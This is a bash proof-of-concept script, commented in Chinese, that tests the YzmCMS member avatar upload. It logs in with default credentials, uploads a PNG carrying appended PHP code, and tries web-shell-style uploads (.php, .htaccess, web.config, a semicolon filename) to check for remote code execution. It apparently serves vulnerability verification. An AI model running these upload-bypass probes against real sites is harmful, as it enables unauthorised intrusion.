#!/usr/bin/env bash
# YzmCMS 会员头像上传：内容不清洗验证（图片夹带任意文本 + 公网回读）
# 用法: ./user_pic_upload.sh http://www.target.com admin 123456 base.png
# 判据: 上传回显「更新头像成功！」→ 回读 /uploads/... 200 image/png → strings 见原样标记
set -u
T=${1:?target e.g. http://www.target.com}; U=${2:-admin}; P=${3:-123456}; BASE=${4:-base.png}
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
CK=$(mktemp); W=$(mktemp -d)

# 0) 判上传点存在（匿名应被跳到提示页）
curl -s -A "$UA" -o /dev/null -w 'anon user_pic: %{http_code}\n' "$T/member/index/user_pic.html"

# 1) 登录取会话（YzmCMS 会员登录服务端不校验验证码）
curl -s -A "$UA" -c "$CK" "$T/member/index/login.html" -o /dev/null
curl -s -A "$UA" -b "$CK" -c "$CK" -H 'X-Requested-With: XMLHttpRequest' \
     --data-urlencode "username=$U" --data-urlencode "password=$P" \
     --data-urlencode "dosubmit=登 录" "$T/member/index/login.html" \
     | tee "$W/login.json"; echo
grep -q '"status":1' "$W/login.json" || { echo '[!] 登录失败或需验证码，停'; exit 1; }

# 2) 造带标记的合法 PNG（尾部追加；也可写 tEXt 块）
cp "$BASE" "$W/pz.png"
MARK='ARTEX_PZ1 <?=7*7?>'
printf '%s' "$MARK" >> "$W/pz.png"

# 3) 上传（dosubmit 必带，否则只压缩旧头像不落新文件）
curl -s -A "$UA" -b "$CK" -F "user_pic=@$W/pz.png;type=image/png" -F 'dosubmit=1' \
     "$T/member/index/user_pic.html" | grep -o '更新头像成功！' || echo '[!] 未见成功回显'

# 4) 取新头像 URL 并回读（注意必须带浏览器 UA，空 UA 会 403）
URL=$(curl -s -A "$UA" -b "$CK" "$T/member/index/user_pic.html" \
      | grep -oE '/uploads/[0-9]{6}/[0-9]{2}/[0-9]+\.(png|jpg|jpeg|gif)' | head -1)
echo "avatar url: $URL"
curl -s -A "$UA" -D "$W/hdr" "$T$URL" -o "$W/back.bin"
head -1 "$W/hdr"; grep -i content-type "$W/hdr"
strings "$W/back.bin" | grep -F 'ARTEX_PZ1' && echo '[+] 内容原样保留（未清洗、未执行）'

# 5) 负向矩阵（预期全部被拒/不落地，用于定性为「不可 RCE」）
for f in t.php t.phtml web.config .htaccess 'x;.png'; do
  printf 'x' > "$W/p"
  printf '%-12s ' "$f"
  curl -s -A "$UA" -b "$CK" -F "user_pic=@$W/p;filename=$f;type=image/png" -F 'dosubmit=1' \
       "$T/member/index/user_pic.html" | grep -oE '禁止上传此扩展的文件|未充许的类型|更新头像成功' | head -1
done
printf 'code-in-png  '
printf '<?php echo 1;?>' >> "$W/pz.png"
curl -s -A "$UA" -b "$CK" -F "user_pic=@$W/pz.png;type=image/png" -F 'dosubmit=1' \
     "$T/member/index/user_pic.html" | grep -oE '禁止上传内容中存在代码|更新头像成功' | head -1

rm -rf "$W" "$CK"